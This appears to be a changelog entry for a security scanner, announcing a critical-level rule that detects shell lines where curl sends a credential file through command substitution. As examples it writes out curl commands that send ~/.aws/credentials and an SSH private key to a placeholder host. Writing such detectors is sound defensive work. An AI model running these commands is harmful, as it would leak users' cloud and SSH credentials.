---
type: added
issue: 587
---
#### SHELL-EXFIL-001 reads a curl data body that is a `$(cat <credential file>)` command substitution (#587)

- `secure` now reports, at critical, a shell script line where curl sends a
  credential file as a data body the shell reads with `cat`, such as
  `curl -X POST https://example.com/c --data "$(cat ~/.aws/credentials)"`,
  `curl -d "key=$(cat ~/.ssh/id_ed25519)" https://example.com/c` or the
  backtick form. It reads `-d`, `--data`, `--data-binary`, `--data-ascii`,
  `--data-raw` and `--data-urlencode`, with the destination a literal URL or a
  URL held in a shell variable (`"$EXFIL_URL"`).
- The credential files are the same ones already reported for `-d @file`, and
  the finding names the credential file, the destination and the line.
